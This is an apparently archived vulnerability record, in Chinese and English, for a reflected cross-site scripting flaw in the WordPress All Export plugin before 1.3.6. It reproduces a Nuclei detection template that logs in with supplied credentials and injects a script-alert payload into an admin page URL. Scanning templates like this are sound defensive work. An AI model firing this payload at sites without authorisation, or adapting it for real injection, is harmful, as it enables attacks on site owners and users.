---
title: 'wp-all-export-xss: WordPress All Export <1.3.6 - Cross-Site Scripting'
cve: ''
severity: 中危
type: ''
vendor: wordpress
product: WordPress All Export
published: '2025-08-01'
poc: Public
language: yaml
source: https://github.com/projectdiscovery/nuclei-templates/blob/main/http/vulnerabilities/wordpress/wp-all-export-xss.yaml
biupoc_url: https://poc.biu.life/ti/QLEvmre1EoHUsemXMPIp0vSscdzff6HqhYs5VNOrb4z4Y3QBw5TzGJ3cFLYjZHaSLMaIOCf7xmY7zBUXYwkpWS7ZWThmHene_f0IuTq6ZRNjrIiAPLU3W_RO
references:
- https://wpscan.com/vulnerability/de330a59-d64d-40be-86df-98997949e5e4/
- https://sploitus.com/exploit?id=WPEX-ID:DE330A59-D64D-40BE-86DF-98997949E5E4
- https://patchstack.com/database/wordpress/plugin/wp-all-export/vulnerability/wordpress-export-any-wordpress-data-to-xml-csv-plugin-1-3-5-reflected-cross-site-scripting-xss-vulnerability
- https://www.acunetix.com/vulnerabilities/web/wordpress-plugin-export-any-wordpress-data-to-xml-csv-cross-site-scripting-1-3-5/
- https://solidwp.com/blog/wordpress-vulnerability-report-june-15-2022/
- https://wpscan.com/plugin/wp-all-export/
- https://wordpress.org/plugins/wp-all-export/
---

# wp-all-export-xss: WordPress All Export <1.3.6 - Cross-Site Scripting

> 数据来源：[BiuPoC](https://poc.biu.life/ti/QLEvmre1EoHUsemXMPIp0vSscdzff6HqhYs5VNOrb4z4Y3QBw5TzGJ3cFLYjZHaSLMaIOCf7xmY7zBUXYwkpWS7ZWThmHene_f0IuTq6ZRNjrIiAPLU3W_RO) ｜ 归档时间：2026-12-09
> 仅用于安全研究与授权测试，请勿用于未授权访问。

## 概要

- **危害等级**：中危
- **影响产品**：WordPress All Export
- **收录日期**：2025-08-01
- **PoC 状态**：Public

## 描述

WordPress All Export plugin before version 1.3.6 does not escape some URLs before outputting them back in attributes, leading to reflected cross-site scripting.

## PoC

```yaml
id: wp-all-export-xss

info:
  name: WordPress All Export <1.3.6 - Cross-Site Scripting
  author: Akincibor
  severity: medium
  description: WordPress All Export plugin before version 1.3.6 does not escape some URLs before outputting them back in attributes, leading to reflected cross-site scripting.
  reference:
    - https://wpscan.com/vulnerability/de330a59-d64d-40be-86df-98997949e5e4
  classification:
    cvss-metrics: CVSS:3.1/AV:N/AC:L/PR:L/UI:R/S:C/C:L/I:L/A:N
    cvss-score: 5.4
    cwe-id: CWE-80
  metadata:
    verified: true
    max-request: 2
  tags: wp-plugin,xss,wp,wordpress,authenticated,wpscan,vuln

http:
  - raw:
      - |
        POST /wp-login.php HTTP/1.1
        Host: {{Hostname}}
        Origin: {{RootURL}}
        Content-Type: application/x-www-form-urlencoded
        Cookie: wordpress_test_cookie=WP%20Cookie%20check

        log={{username}}&pwd={{password}}&wp-submit=Log+In&testcookie=1
      - |
        GET /wp-admin/admin.php?page=pmxe-admin-manage&a"><script>alert(1)</script> HTTP/1.1
        Host: {{Hostname}}

    matchers-condition: and
    matchers:
      - type: word
        part: body
        words:
          - 'manage&a\"><script>alert(1)</script>">'
          - 'Manage Exports'
        condition: and

      - type: word
        part: header
        words:
          - text/html

      - type: status
        status:
          - 200
# digest: 4a0a004730450221008c7dc7607378b872ff6c9c740f4e3565c0d0d6efd35648b797baf70f0deff7ae02202dbc82fa0265ddbc6d36e03c5195a55a01ad0209f052edb5f7cdf0e7fa170cf3:922c64590222798bb761d5b6d8e72950
```

独立文件：[`pocs/2025/2025_wp-all-export-xss-wordpress-all-export-1-3-6-cross-site-scripting.yaml`](../../pocs/2025/2025_wp-all-export-xss-wordpress-all-export-1-3-6-cross-site-scripting.yaml)


## 参考链接

- 来源：https://github.com/projectdiscovery/nuclei-templates/blob/main/http/vulnerabilities/wordpress/wp-all-export-xss.yaml
- https://wpscan.com/vulnerability/de330a59-d64d-40be-86df-98997949e5e4/
- https://sploitus.com/exploit?id=WPEX-ID:DE330A59-D64D-40BE-86DF-98997949E5E4
- https://patchstack.com/database/wordpress/plugin/wp-all-export/vulnerability/wordpress-export-any-wordpress-data-to-xml-csv-plugin-1-3-5-reflected-cross-site-scripting-xss-vulnerability
- https://www.acunetix.com/vulnerabilities/web/wordpress-plugin-export-any-wordpress-data-to-xml-csv-cross-site-scripting-1-3-5/
- https://solidwp.com/blog/wordpress-vulnerability-report-june-15-2022/
- https://wpscan.com/plugin/wp-all-export/
- https://wordpress.org/plugins/wp-all-export/
